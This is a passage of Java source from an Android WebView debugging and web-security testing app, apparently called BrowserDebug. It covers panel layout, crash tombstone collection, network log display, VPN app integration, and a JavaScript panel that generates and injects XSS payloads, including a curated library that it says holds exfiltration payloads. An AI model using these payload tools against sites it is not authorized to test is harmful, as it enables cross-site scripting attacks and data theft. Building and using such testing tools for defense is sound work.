        Button b = button(label); b.setTextSize(10); b.setOnClickListener(v -> { activePanel = key; if (panelHidden) { panelHidden = false; if (panelHeightFraction <= 0.01f) panelHeightFraction = PANEL_HALF; applyPanelHeight(); savePanelPrefs(); } filterInput.setVisibility(key.equals("CONSOLA") || key.equals("RED") ? View.VISIBLE : View.GONE); paintToolButtons(); renderNow(); if (toolScrollView != null) toolScrollView.post(() -> toolScrollView.smoothScrollTo(Math.max(0, v.getLeft() - dp(8)), 0)); });
        toolButtons.put(key, b);
        row.addView(b, new LinearLayout.LayoutParams(dp(92), dp(38)));
        paintToolButtons();
    }

    // Pinta la barra de herramientas con la paleta azul neón: la pestaña
    // activa lleva fondo neón #00E5FF con texto casi negro #04121F en
    // negrita; las inactivas, fondo azul profundo #0A1628 con texto azul
    // grisáceo #7FB8E6. Se llama al crear cada botón y al cambiar de
    // pestaña, porque renderPanel() solo repinta el contenido del panel.
    private void paintToolButtons() {
        for (java.util.Map.Entry<String, Button> e : toolButtons.entrySet()) {
            Button b = e.getValue();
            if (b == null) continue;
            if (e.getKey().equals(activePanel)) {
                b.setBackgroundColor(NEON_BLUE);
                b.setTextColor(NEON_BLUE_ON_NEON);
                b.setTypeface(Typeface.DEFAULT_BOLD);
            } else {
                b.setBackgroundColor(NEON_TOOLBAR_BG);
                b.setTextColor(NEON_BLUE_INACTIVE);
                b.setTypeface(Typeface.DEFAULT);
            }
        }
    }

    // ---------- Panel redimensionable (v3.9) ----------
    private SharedPreferences prefs() { return getSharedPreferences("browserdebug", MODE_PRIVATE); }

    private void loadPanelPrefs() {
        try {
            SharedPreferences p = prefs();
            panelHeightFraction = p.getFloat("panel_height_fraction_v39", 0.5f);
            if (panelHeightFraction < 0f || panelHeightFraction > 0.75f) panelHeightFraction = 0.5f;
            panelHidden = p.getBoolean("panel_hidden_v39", false);
            autoScanOnLoad = p.getBoolean("auto_scan_on_load_v39", false);
        } catch (Exception ignored) { panelHeightFraction = 0.5f; panelHidden = false; autoScanOnLoad = false; }
    }

    private void savePanelPrefs() {
        try { prefs().edit().putFloat("panel_height_fraction_v39", panelHeightFraction).putBoolean("panel_hidden_v39", panelHidden).putBoolean("auto_scan_on_load_v39", autoScanOnLoad).apply(); } catch (Exception ignored) { }
    }

    // El WebView ocupa el resto: los pesos de WebView y panel suman 1.
    // Colapsado (fracción 0 u oculto) el panel desaparece y solo queda
    // la barra de pestañas (toolScroll, fuera del panel).
    private void applyPanelHeight() {
        if (rootLayout == null || webView == null || panelLayout == null) return;
        rootLayout.setWeightSum(1.0f);
        boolean collapsed = panelHidden || panelHeightFraction <= 0.01f;
        if (collapsed) {
            panelLayout.setVisibility(View.GONE);
            webView.setLayoutParams(new LinearLayout.LayoutParams(-1, 0, 1.0f));
        } else {
            panelLayout.setVisibility(View.VISIBLE);
            float frac = Math.max(0.05f, Math.min(0.75f, panelHeightFraction));
            webView.setLayoutParams(new LinearLayout.LayoutParams(-1, 0, 1.0f - frac));
            panelLayout.setLayoutParams(new LinearLayout.LayoutParams(-1, 0, frac));
        }
        if (panelToggleButton != null) panelToggleButton.setText(collapsed ? "▸ Panel" : "▾ Panel");
        webView.requestLayout();
        panelLayout.requestLayout();
    }

    // Durante un escaneo el panel se colapsa para que se vea la página;
    // la altura elegida por el usuario se guarda aparte y se restaura al
    // terminar (o al detener). No se toca la preferencia guardada.
    private void collapsePanelForScan() {
        if (panelCollapsedForScan) return;
        panelFractionBeforeScan = panelHeightFraction;
        panelCollapsedForScan = true;
        panelHeightFraction = 0f;
        applyPanelHeight();
    }

    private void restorePanelAfterScan() {
        if (!panelCollapsedForScan) return;
        panelCollapsedForScan = false;
        panelHeightFraction = panelFractionBeforeScan;
        panelHidden = false;
        applyPanelHeight();
    }

    private void navigate(String raw) {
        String input = raw.trim(); if (input.isEmpty()) return; String url;
        if (input.matches("^[a-zA-Z][a-zA-Z0-9+.-]*://.*")) url = input;
        else if (input.contains(".") && !input.contains(" ")) url = "https://" + input;
        else url = "https://www.google.com/search?q=" + Uri.encode(input);
        jsBundlesSummary = null;
        jsBundlesJson = null;
        jsPayloadLabels.clear();
        jsPayloadValues.clear();
        jsSinkResults = null;
        jsSinkAnalyzing = false;
        jsSinkFindings.clear();
        dnsResults.clear();
        dnsExpanded.clear();
        dnsResolving = false;
        crawlResults.clear();
        crawlStatus = null;
        techResults = null;
        xssTestResult = null;
        xssTestActive = false;
        clearCoverageState();
        paramMinerRunning = false;
        paramMinerStatus = null;
        paramMinerUrl = null;
        paramMinerSource.clear();
        paramMinerResults.clear();
        paramMinerEvidence.clear();
        paramMinerEndpoint.clear();
        paramMinerOmittedList.clear();
        paramMinerFindings.clear();
        paramMinerKnown.clear();
        restorePanelAfterScan();
        webView.loadUrl(url); status.setText("Cargando…");
    }

    private void addConsole(String level, String message, String source) {
        String entry = String.format(Locale.US, "[%s] %s\n%s", level, message, source);
        runOnUiThread(() -> { appendLimited(consoleRecords, entry); if (activePanel.equals("CONSOLA")) requestRender(); });
    }
    private void addNetwork(String entry) {
        synchronized (networkRecords) { appendLimited(networkRecords, entry); }
        runOnUiThread(() -> { if (activePanel.equals("RED")) requestRender(); });
    }
    private void appendLimited(List<String> records, String entry) { synchronized (records) { if (records.size() >= MAX_RECORDS) records.remove(0); records.add(entry); } }

    // Tombstones (v3.8): al arrancar, en hilo de fondo, recoge los cierres
    // nativos del propio proceso que el sistema guardó. ApplicationExitInfo
    // existe desde API 30 y getTraceInputStream() para REASON_CRASH_NATIVE
    // desde API 31: el sistema ya entrega el tombstone a la propia app, sin
    // NDK ni librerías externas. Los errores no crashean el arranque: solo
    // dejan un aviso en la consola.
    @android.annotation.TargetApi(android.os.Build.VERSION_CODES.R)
    private void collectNativeTombstones() {
        if (android.os.Build.VERSION.SDK_INT < android.os.Build.VERSION_CODES.R) return;
        new Thread(() -> {
            try {
                android.app.ActivityManager am = (android.app.ActivityManager) getSystemService(ACTIVITY_SERVICE);
                if (am == null) return;
                java.util.List<android.app.ApplicationExitInfo> exits = am.getHistoricalProcessExitReasons(getPackageName(), 0, 10);
                if (exits == null) return;
                java.io.File dir = tombstoneDir();
                for (android.app.ApplicationExitInfo info : exits) {
                    if (info.getReason() != android.app.ApplicationExitInfo.REASON_CRASH_NATIVE) continue;
                    String stamp = new java.text.SimpleDateFormat("yyyyMMdd_HHmmss", java.util.Locale.US).format(new java.util.Date(info.getTimestamp()));
                    if (tombstoneExistsForTimestamp(dir, stamp)) continue;
                    String name = "tombstone_" + stamp + "_" + info.getPid() + ".txt";
                    java.io.File target = new java.io.File(dir, name);
                    boolean saved = false;
                    if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.S) {
                        java.io.InputStream in = null;
                        try {
                            in = info.getTraceInputStream();
                            if (in != null) saved = copyStreamToFile(in, target);
                        } catch (Exception ignored) { saved = false; } finally { closeQuietly(in); }
                    }
                    if (!saved) saveTombstoneFile(name, tombstoneSummary(info));
                    pruneTombstones(dir);
                }
            } catch (Exception e) {
                addConsole("WARNING", "No se pudieron leer los tombstones: " + e.getMessage(), "tombstones");
            }
        }).start();
    }

    private java.io.File tombstoneDir() {
        java.io.File dir = new java.io.File(getFilesDir(), TOMBSTONE_DIR);
        if (!dir.exists()) dir.mkdirs();
        return dir;
    }

    private boolean tombstoneExistsForTimestamp(java.io.File dir, String stamp) {
        java.io.File[] files = dir.listFiles();
        if (files == null) return false;
        String prefix = "tombstone_" + stamp + "_";
        for (java.io.File f : files) if (f.getName().startsWith(prefix)) return true;
        return false;
    }

    // Conserva como máximo MAX_TOMBSTONES archivos (tombstones y
    // render-gone), borrando los más viejos por fecha de modificación.
    private void pruneTombstones(java.io.File dir) {
        java.io.File[] files = dir.listFiles();
        if (files == null || files.length <= MAX_TOMBSTONES) return;
        java.util.Arrays.sort(files, (a, b) -> Long.compare(a.lastModified(), b.lastModified()));
        for (int i = 0; i < files.length - MAX_TOMBSTONES; i++) files[i].delete();
    }

    @android.annotation.TargetApi(android.os.Build.VERSION_CODES.R)
    private String tombstoneSummary(android.app.ApplicationExitInfo info) {
        String date = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss", java.util.Locale.US).format(new java.util.Date(info.getTimestamp()));
        return "Tombstone del proceso (sin trace del sistema)\n"
                + "Fecha: " + date + "\n"
                + "PID: " + info.getPid() + "\n"
                + "Reason: REASON_CRASH_NATIVE (" + info.getReason() + ")\n"
                + "Status: " + info.getStatus() + "\n"
                + "Descripción: " + (info.getDescription() == null ? "sin descripción" : info.getDescription()) + "\n";
    }

    private boolean copyStreamToFile(java.io.InputStream in, java.io.File target) {
        try (java.io.OutputStream out = new java.io.FileOutputStream(target)) {
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            return true;
        } catch (Exception e) {
            target.delete();
            return false;
        }
    }

    private void closeQuietly(java.io.Closeable c) {
        if (c == null) return;
        try { c.close(); } catch (Exception ignored) { }
    }

    private void saveTombstoneFile(String name, String text) {
        try {
            java.io.File dir = tombstoneDir();
            java.io.File target = new java.io.File(dir, name);
            try (java.io.FileOutputStream out = new java.io.FileOutputStream(target)) {
                out.write(text.getBytes(java.nio.charset.StandardCharsets.UTF_8));
            }
            pruneTombstones(dir);
        } catch (Exception ignored) { }
    }

    private String formatFileSize(long bytes) {
        if (bytes < 1024) return bytes + " B";
        return String.format(java.util.Locale.US, "%.1f KB", bytes / 1024.0);
    }

    private void renderPanel() {
        if (panelContent == null) return;
        panelContent.removeAllViews();
        terminalView = null;
        if (activePanel.equals("VPN")) {
            showVpnPanel();
        } else if (activePanel.equals("JS")) {
            showJsPanel();
        } else if (activePanel.equals("OWASP")) {
            showOwaspPanel();
        } else if (activePanel.equals("REPETIDOR")) {
            showRepeaterPanel();
        } else if (activePanel.equals("RECON")) {
            showReconPanel();
        } else if (activePanel.equals("PARAMMINER")) {
            showParamMinerPanel();
        } else if (activePanel.equals("DISPOSITIVO")) {
            showDevicePanel();
        } else if (activePanel.equals("REPORTE")) {
            showReportPanel();
        } else if (activePanel.equals("TERMINAL")) {
            showTerminalPanel();
        } else if (activePanel.equals("RED")) {
            showToolView("Solicitudes", BuildConfig.DEBUG ? "CAPTURANDO" : "LIMITADO", "Vista independiente de Network CDP: requestId, método, URL, status, tipo y timing.", "0 solicitudes", "0 errores", "0 B");
            renderCdpNetworkRecords();
        } else {
            List<String> records = activePanel.equals("RED") ? networkRecords : consoleRecords;
            String query = filterInput.getText().toString().toLowerCase(Locale.ROOT);
            boolean hasQuery = !query.isEmpty();
            int shown = 0;
            boolean truncated = false;
            synchronized (records) {
                for (int i = records.size()-1; i >= 0; i--) {
                    if (shown >= MAX_RENDERED_ROWS) { truncated = true; break; }
                    String entry = records.get(i);
                    // Sin filtro no se paga el toLowerCase() de cada registro.
                    if (hasQuery && !entry.toLowerCase(Locale.ROOT).contains(query)) continue;
                    int color = entry.contains("ERROR") ? Color.rgb(255,120,120) : entry.contains("WARNING") || entry.contains("WARN") ? Color.rgb(255,205,100) : Color.rgb(215,220,230);
                    addPanelText(entry, color);
                    shown++;
                }
            }
            if (truncated) addPanelText("Mostrando los " + MAX_RENDERED_ROWS + " registros más recientes. Usa el filtro o Borrar para reducir la lista.", Color.LTGRAY);
        }
    }
    private void addPanelText(String text, int color) { TextView row = new TextView(this); row.setText(text); row.setTextSize(11); row.setTextColor(color); row.setPadding(dp(4), dp(5), dp(4), dp(5)); panelContent.addView(row); }

    private void addCdpNetwork(String record) {
        synchronized (cdpNetworkRecords) { appendLimited(cdpNetworkRecords, record); }
        runOnUiThread(() -> { if (activePanel.equals("RED")) requestRender(); });
    }

    private void renderCdpNetworkRecords() {
        synchronized (cdpNetworkRecords) {
            if (cdpNetworkRecords.isEmpty()) {
                addPanelText("CDP aún no ha recibido eventos de Network.", Color.LTGRAY);
                return;
            }
            addPanelText("Eventos CDP Network · " + cdpNetworkRecords.size(), NEON_BLUE_HEADING);
            addPanelButton(showCollapsedNetwork ? "Ocultar recursos estáticos colapsados" : "Mostrar recursos estáticos colapsados", v -> { showCollapsedNetwork = !showCollapsedNetwork; renderNow(); });
            // v3.3 (D): primera pasada para saber qué requestId son
            // recursos estáticos colapsables (se recorren al revés al
            // pintar, y la RESPONSE llega antes que su REQUEST).
            java.util.HashSet<String> collapsedIds = new java.util.HashSet<>();
            java.util.LinkedHashMap<String, Integer> collapsedByHost = new java.util.LinkedHashMap<>();
            for (String rec : cdpNetworkRecords) {
                if (rec.startsWith("REQUEST ") && isCollapsedNetworkEntry(rec)) {
                    String id = cdpRequestId(rec);
                    if (id != null) collapsedIds.add(id);
                    String host = networkEntryHost(rec);
                    Integer n = collapsedByHost.get(host);
                    collapsedByHost.put(host, (n == null ? 0 : n) + 1);
                }
            }
            if (!collapsedByHost.isEmpty() && !showCollapsedNetwork) {
                for (java.util.Map.Entry<String, Integer> e : collapsedByHost.entrySet()) {
                    addPanelText("• " + e.getValue() + " recursos estáticos colapsados (" + e.getKey() + ")", Color.LTGRAY);
                }
            }
            int shown = 0;
            for (int i = cdpNetworkRecords.size() - 1; i >= 0 && shown < MAX_RENDERED_ROWS; i--) {
                String rec = cdpNetworkRecords.get(i);
                String reqId = cdpRequestId(rec);
                if (reqId != null && collapsedIds.contains(reqId)) {
                    if (showCollapsedNetwork) { addPanelText(rec, Color.rgb(150, 155, 165)); shown++; }
                    continue;
                }
                if (rec.startsWith("REQUEST ") && isCollapsedNetworkEntry(rec)) {
                    if (showCollapsedNetwork) { addPanelText(rec, Color.rgb(150, 155, 165)); shown++; }
                    continue;
                }
                addPanelText(rec, Color.rgb(215, 220, 230));
                shown++;
            }
            if (cdpNetworkRecords.size() > MAX_RENDERED_ROWS) addPanelText("Mostrando los " + MAX_RENDERED_ROWS + " eventos más recientes.", Color.LTGRAY);
        }
    }

    // v3.3 (D): un registro de red es "estático colapsable" si es un
    // recurso estático (css, fuentes, imágenes, favicon) o telemetría
    // (Analytics/GTM). Documentos y POST nunca se colapsan. No se pierde
    // ninguna entrada: solo se agrupa en la vista y en la exportación.
    private boolean isCollapsedNetworkEntry(String entry) {
        if (entry == null) return false;
        if (entry.contains("  DOCUMENTO  ")) return false;
        String lower = entry.toLowerCase(java.util.Locale.ROOT);
        if (lower.startsWith("request ")) {
            String[] parts = entry.split("  ", -1);
            if (parts.length >= 3 && "post".equals(parts[2].trim().toLowerCase(java.util.Locale.ROOT))) return false;
        } else if (entry.startsWith("POST")) return false;
        if (lower.contains("googletagmanager.com") || lower.contains("google-analytics.com")) return true;
        int urlStart = lower.indexOf("https://");
        if (urlStart < 0) urlStart = lower.indexOf("http://");
        if (urlStart < 0) return false;
        int urlEnd = lower.indexOf('\n', urlStart);
        String url = urlEnd < 0 ? lower.substring(urlStart) : lower.substring(urlStart, urlEnd);
        int q = url.indexOf('?'); if (q >= 0) url = url.substring(0, q);
        int h = url.indexOf('#'); if (h >= 0) url = url.substring(0, h);
        return url.endsWith(".css") || url.endsWith(".woff2") || url.endsWith(".woff") || url.endsWith(".ttf")
                || url.endsWith(".jpg") || url.endsWith(".jpeg") || url.endsWith(".png") || url.endsWith(".webp")
                || url.endsWith(".svg") || url.endsWith(".ico") || url.contains("/favicon");
    }

    private String networkEntryHost(String entry) {
        if (entry == null) return "(sin dominio)";
        try {
            int s = entry.indexOf("://");
            if (s < 0) return "(sin dominio)";
            int e = entry.indexOf('/', s + 3);
            if (e < 0) e = entry.indexOf('\n', s + 3);
            if (e < 0) e = entry.length();
            return entry.substring(s + 3, e);
        } catch (Exception ignored) { return "(sin dominio)"; }
    }

    private String cdpRequestId(String rec) {
        if (rec == null) return null;
        String[] parts = rec.split("  ", -1);
        if (parts.length < 2) return null;
        if (!parts[0].equals("REQUEST") && !parts[0].equals("RESPONSE") && !parts[0].equals("FINISHED") && !parts[0].equals("FAILED")) return null;
        return parts[1];
    }

    private void showToolView(String title, String state, String description, String metricOne, String metricTwo, String metricThree) {
        addPanelText(title + "   •   " + state, NEON_BLUE_HEADING);
        addPanelText(description, Color.LTGRAY);
        // La animación es decorativa: si falla, el panel se muestra sin ella.
        if (state.equals("CAPTURANDO") || state.equals("PENDIENTE CDP") || state.equals("NORMAL")) {
            try { panelContent.addView(lottie(R.raw.browserdebug_loading), new LinearLayout.LayoutParams(-1, dp(68))); } catch (Exception ignored) { }
        } else if (state.equals("SIN DATOS") || state.equals("SIN CONEXIONES") || state.equals("SELECCIONA")) {
            try { panelContent.addView(lottie(R.raw.browserdebug_empty_state), new LinearLayout.LayoutParams(-1, dp(82))); } catch (Exception ignored) { }
        }
        addPanelText("────────────────────────\n" + metricOne + "\n" + metricTwo + "\n" + metricThree, Color.rgb(215, 220, 230));
    }

    /**
     * Vista nueva en cada repintado, como en v1.0. La composición parseada se
     * cachea aparte (se pide una sola vez por animación): los repintados
     * siguientes usan setComposition() con la composición ya lista, sin
     * volver a parsear el JSON de loading (526 KB).
     */
    private LottieAnimationView lottie(int rawResource) {
        LottieAnimationView animation = new LottieAnimationView(this);
        boolean isLoading = rawResource == R.raw.browserdebug_loading;
        LottieComposition cached = isLoading ? loadingComposition : emptyComposition;
        if (cached != null) {
            animation.setComposition(cached);
        } else {
            animation.setAnimation(rawResource);
            boolean requested = isLoading ? loadingCompositionRequested : emptyCompositionRequested;
            if (!requested) {
                if (isLoading) loadingCompositionRequested = true; else emptyCompositionRequested = true;
                LottieCompositionFactory.fromRawRes(this, rawResource)
                        .addListener(composition -> { if (isLoading) loadingComposition = composition; else emptyComposition = composition; });
            }
        }
        animation.setRepeatCount(-1);
        animation.setScaleType(ImageView.ScaleType.CENTER_INSIDE);
        animation.setBackgroundColor(Color.TRANSPARENT);
        animation.playAnimation();
        return animation;
    }

    // VPN y Zero Trust: BrowserDebug no incrusta su propio túnel VPN (eso
    // exigiría un VpnService y duplicar el cliente WireGuard). Integra las
    // apps oficiales: Tailscale (com.tailscale.ipn) y Cloudflare One Agent
    // (com.cloudflare.cloudflareoneagent, el cliente Zero Trust actual; el
    // inicio de sesión Zero Trust en la app 1.1.1.1 ya no se admite).
    private static final String TAILSCALE_PACKAGE = "com.tailscale.ipn";
    private static final String CLOUDFLARE_ONE_PACKAGE = "com.cloudflare.cloudflareoneagent";
    private static final String WARP_PACKAGE = "com.cloudflare.onedotonedotonedotone";

    private void showVpnPanel() {
        addPanelText("VPN y Zero Trust", NEON_BLUE_HEADING);
        addPanelText("BrowserDebug usa las apps oficiales como túnel; aquí solo se controla y se comprueba su estado.", Color.LTGRAY);

        addPanelText("Tailscale", Color.WHITE);
        boolean tailscaleInstalled = isAppInstalled(TAILSCALE_PACKAGE);
        if (!tailscaleInstalled) {
            addPanelText("No instalado. Instálalo e inicia sesión con tu tailnet para poder conectar.", Color.rgb(255, 205, 100));
            addPanelButton("Instalar Tailscale", v -> openAppOrInstall(TAILSCALE_PACKAGE));
        } else {
            boolean connected = isTailscaleConnected();
            addPanelText("Estado: " + (connected ? "CONECTADO (IP 100.64.0.0/10 detectada)" : "DESCONECTADO"), connected ? Color.rgb(105, 205, 150) : Color.LTGRAY);
            if (connected) {
                addPanelButton("Desconectar Tailscale", v -> { sendTailscaleCommand("com.tailscale.ipn.DISCONNECT_VPN"); Toast.makeText(this, "Desconectando Tailscale…", Toast.LENGTH_SHORT).show(); });
            } else {
                addPanelButton("Conectar Tailscale", v -> { sendTailscaleCommand("com.tailscale.ipn.CONNECT_VPN"); Toast.makeText(this, "Conectando Tailscale… pulsa Actualizar estado en unos segundos.", Toast.LENGTH_SHORT).show(); });
            }
            addPanelButton("Abrir Tailscale", v -> openAppOrInstall(TAILSCALE_PACKAGE));
            addPanelText("Requiere haber iniciado sesión en Tailscale y aceptado el permiso VPN al menos una vez.", Color.LTGRAY);
        }
        addPanelButton("Actualizar estado", v -> renderNow());

        addPanelText("Cloudflare Zero Trust", Color.WHITE);
        addPanelText("El cliente Zero Trust actual es Cloudflare One Agent. El alta en tu equipo se hace dentro de esa app; si tu equipo aún no existe, primero hay que activar Access en el panel de Cloudflare.", Color.LTGRAY);
        if (isAppInstalled(CLOUDFLARE_ONE_PACKAGE)) {
            addPanelButton("Abrir Cloudflare One", v -> openAppOrInstall(CLOUDFLARE_ONE_PACKAGE));
        } else {
            addPanelButton("Instalar Cloudflare One", v -> openAppOrInstall(CLOUDFLARE_ONE_PACKAGE));
        }
        addPanelText("WARP básico (1.1.1.1) no es Zero Trust: solo cifra el tráfico, sin acceso a tu equipo.", Color.LTGRAY);
        addPanelButton(isAppInstalled(WARP_PACKAGE) ? "Abrir 1.1.1.1 (WARP)" : "Instalar 1.1.1.1 (WARP)", v -> openAppOrInstall(WARP_PACKAGE));
    }

    private void addPanelButton(String label, View.OnClickListener listener) {
        Button b = button(label); b.setOnClickListener(listener); panelContent.addView(b);
    }

    private boolean isAppInstalled(String pkg) {
        try { return getPackageManager().getLaunchIntentForPackage(pkg) != null; } catch (Exception e) { return false; }
    }

    /** Tailscale asigna IPs en 100.64.0.0/10; si hay una interfaz con una, el túnel está activo. */
    private boolean isTailscaleConnected() {
        try {
            Enumeration<NetworkInterface> interfaces = NetworkInterface.getNetworkInterfaces();
            while (interfaces.hasMoreElements()) {
                Enumeration<InetAddress> addresses = interfaces.nextElement().getInetAddresses();
                while (addresses.hasMoreElements()) {
                    byte[] ip = addresses.nextElement().getAddress();
                    if (ip.length == 4 && (ip[0] & 0xff) == 100 && (ip[1] & 0xff) >= 64 && (ip[1] & 0xff) <= 127) return true;
                }
            }
        } catch (Exception ignored) { }
        return false;
    }

    /** Broadcast documentado de Tailscale para conectar/desconectar su VPN. */
    private void sendTailscaleCommand(String action) {
        Intent intent = new Intent(action);
        intent.setClassName(TAILSCALE_PACKAGE, TAILSCALE_PACKAGE + ".IPNReceiver");
        try { sendBroadcast(intent); } catch (Exception e) { Toast.makeText(this, "No se pudo enviar la orden a Tailscale", Toast.LENGTH_SHORT).show(); }
    }

    private void openAppOrInstall(String pkg) {
        Intent launch = getPackageManager().getLaunchIntentForPackage(pkg);
        if (launch != null) { startActivity(launch); return; }
        try {
            startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse("market://details?id=" + pkg)));
        } catch (Exception e) {
            try { startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse("https://play.google.com/store/apps/details?id=" + pkg))); }
            catch (Exception ignored) { Toast.makeText(this, "No se pudo abrir Play Store", Toast.LENGTH_SHORT).show(); }
        }
    }

    // JavaScript y bundles: evalúa expresiones JS en la página actual y
    // analiza los bundles JS cargados (Resource Timing: URL, tamaño
    // transferido y duración). La expresión escrita se conserva en
    // jsExpression porque el panel se reconstruye en cada repintado.
    private void showJsPanel() {
        addPanelText("JavaScript y bundles", NEON_BLUE_HEADING);
        addPanelText("Evalúa JavaScript en la página actual y revisa los bundles JS que cargó.", Color.LTGRAY);

        addPanelText("Resolver JavaScript", Color.WHITE);
        EditText jsInput = new EditText(this);
        jsInput.setSingleLine(false);
        jsInput.setTextColor(Color.WHITE);
        jsInput.setHintTextColor(Color.LTGRAY);
        jsInput.setHint("Ej.: document.title");
        jsInput.setTextSize(12);
        jsInput.setPadding(dp(8), dp(6), dp(8), dp(6));
        jsInput.setBackgroundColor(Color.rgb(43, 48, 58));
        jsInput.setText(jsExpression);
        jsInput.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { jsExpression = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        panelContent.addView(jsInput, new LinearLayout.LayoutParams(-1, dp(72)));
        addPanelButton("Ejecutar JS", v -> runJsExpression());
        addPanelText("Inspeccionar elemento", Color.WHITE);
        addPanelButton("Inspeccionar elemento tocado", v -> inspectTouchedElement());

        addPanelText("Bundles JavaScript", Color.WHITE);
        addPanelButton("Analizar bundles JS", v -> analyzeJsBundles());
        if (jsBundlesSummary != null) addPanelText(jsBundlesSummary, Color.rgb(215, 220, 230));
        else addPanelText("Aún no se han analizado los bundles de esta página.", Color.LTGRAY);

        addPanelText("Payloads desde bundles", Color.WHITE);
        addPanelText("Genera payloads XSS a partir de las librerías detectadas en los bundles escaneados (por nombre en la URL), de los sumideros encontrados en su contenido y de payloads genéricos basados en eventos. Toca uno para probarlo directamente.", Color.LTGRAY);
        addPanelButton("Generar payloads desde bundles", v -> generatePayloadsFromBundles());
        for (int i = 0; i < jsPayloadLabels.size(); i++) {
            final String value = jsPayloadValues.get(i);
            final String context = i < jsPayloadContexts.size() ? jsPayloadContexts.get(i) : null;
            addPanelButton((i + 1) + " · " + jsPayloadLabels.get(i), v -> runGeneratedPayload(value, context));
        }
        if (jsBundlesJson != null && jsPayloadValues.isEmpty()) addPanelText("Aún no se han generado payloads para estos bundles.", Color.LTGRAY);

        addPanelText("Crear payloads desde eventos, registro y consola", Color.WHITE);
        addPanelText("Añade payloads a la lista de arriba a partir de lo que la página ya muestra: los eventos que usa (onclick, onload…), los parámetros del registro de solicitudes y los identificadores y URLs de la consola. Las URLs con payload se cargan en el navegador al tocarlas; el resto se prueba en el contenedor.", Color.LTGRAY);
        addPanelButton("Desde eventos de la página", v -> generatePayloadsFromEvents());
        addPanelButton("Desde el registro (Solicitudes)", v -> generatePayloadsFromLog());
        addPanelButton("Desde la consola", v -> generatePayloadsFromConsole());
        if (jsGenSourceResult != null) addPanelText(jsGenSourceResult, Color.rgb(215, 220, 230));

        addPanelText("Biblioteca de payloads", Color.WHITE);
        addPanelText("127 payloads curados de tres repositorios públicos (theWeborion/xss-bypass-techniques, pgaijin66/XSS-Payloads y hakluke/weaponised-XSS-payloads). Toca una categoría y luego un payload para probarlo directamente. Los marcados (clic), (ratón) o (tecla) necesitan interacción, y los de exfiltración no disparan alert: solo sirven con un servidor de escucha propio.", Color.LTGRAY);
        for (String cat : xssLibraryCategories()) {
            final String c = cat;
            addPanelButton((libraryCategory.equals(c) ? "● " : "") + c + " (" + xssLibraryByCategory(c).size() + ")", v -> { libraryCategory = c; renderNow(); });
        }
        for (String[] row : xssLibraryByCategory(libraryCategory)) {
            final String value = row[2];
            final String tag = row[1];
            final String context = detectPayloadContext(value);
            String label = value.length() > 80 ? value.substring(0, 80) + "…" : value;
            if (!tag.isEmpty()) label += "  (" + tag + ")";
            final String fLabel = label;
            addPanelButton(fLabel, v -> { xssPayload = value; xssTestContext = context; testXssPayload(); });
        }

        addPanelText("Sumideros en el contenido", Color.WHITE);
        addPanelText("Descarga el código de los bundles (máx. 5, hasta 200 KB cada uno) y busca sumideros peligrosos: innerHTML, document.write, eval, Function, insertAdjacentHTML, .html() y más. Los sumideros encontrados generan payloads en la lista de arriba.", Color.LTGRAY);
        addPanelButton(jsSinkAnalyzing ? "Analizando sumideros…" : "Analizar sumideros en bundles", v -> analyzeBundleSinks());
        if (jsSinkResults != null) addPanelText(jsSinkResults, Color.rgb(215, 220, 230));

        // v3.5: SAST con las reglas conservadoras de FZZ sobre los
        // bundles cargados. Solo indicadores con revisión manual.
        addPanelText("SAST en bundles (FZZ)", Color.WHITE);
        addPanelText("Reglas conservadoras sobre el código de los bundles: innerHTML, document.write, eval, Function y asignaciones a .src / href / location.href. Reporta regla, bundle, línea aproximada, severidad, detalle y fragmento. Un indicador no prueba explotación.", Color.LTGRAY);
        addPanelButton(fzzSastRunning ? "Analizando SAST…" : "Analizar SAST en bundles", v -> runFzzSast());
        if (fzzSastResults != null) addPanelText(fzzSastResults, Color.rgb(215, 220, 230));
        if (!fzzSastFindings.isEmpty()) {
            StringBuilder sastOut = new StringBuilder("Indicadores SAST:\n");
            for (String f : fzzSastFindings) sastOut.append("• ").append(f).append("\n");
            addPanelText(sastOut.toString(), Color.rgb(215, 220, 230));
        }

        addPanelText("Probar payload XSS", Color.WHITE);
        addPanelText("Inyecta el payload en un contenedor de prueba de la página actual y detecta si ejecuta JavaScript (alert/confirm/prompt). Solo actúa en la página que tú cargaste.", Color.LTGRAY);
        EditText xssInput = new EditText(this);
        xssInput.setSingleLine(false);
        xssInput.setTextColor(Color.WHITE);
        xssInput.setHintTextColor(Color.LTGRAY);
        xssInput.setHint("Ej.: <img src=x onerror=alert('XSS')>");
        xssInput.setTextSize(12);
        xssInput.setPadding(dp(8), dp(6), dp(8), dp(6));
        xssInput.setBackgroundColor(Color.rgb(43, 48, 58));
        xssInput.setText(xssPayload);
        xssInput.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { xssPayload = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        panelContent.addView(xssInput, new LinearLayout.LayoutParams(-1, dp(72)));
        addPanelButton("Probar payload XSS", v -> testXssPayload());
        addPanelButton("Ejemplo clásico", v -> { xssPayload = "<img src=x onerror=alert('XSS')>"; renderNow(); });
        if (xssTestResult != null) addPanelText(xssTestResult, xssTestResult.startsWith("VULNERABLE") ? Color.rgb(255, 120, 120) : Color.rgb(215, 220, 230));

        addPanelText("Errores JS recientes", Color.WHITE);
        int errors = 0;
        synchronized (consoleRecords) {
            for (int i = consoleRecords.size() - 1; i >= 0 && errors < 20; i--) {
                String entry = consoleRecords.get(i);
                if (!entry.contains("ERROR")) continue;
                addPanelText(entry, Color.rgb(255, 120, 120));
                errors++;
            }
        }
        if (errors == 0) addPanelText("Sin errores JS registrados en la consola.", Color.LTGRAY);
    }

    private void runJsExpression() {
        String expression = jsExpression.trim();
        if (expression.isEmpty()) { Toast.makeText(this, "Escribe una expresión JavaScript", Toast.LENGTH_SHORT).show(); return; }
        String js = "(function(){try{var r = (" + expression + ");"
                + "return (r === undefined ? 'undefined' : (typeof r === 'object' ? JSON.stringify(r) : String(r)));"
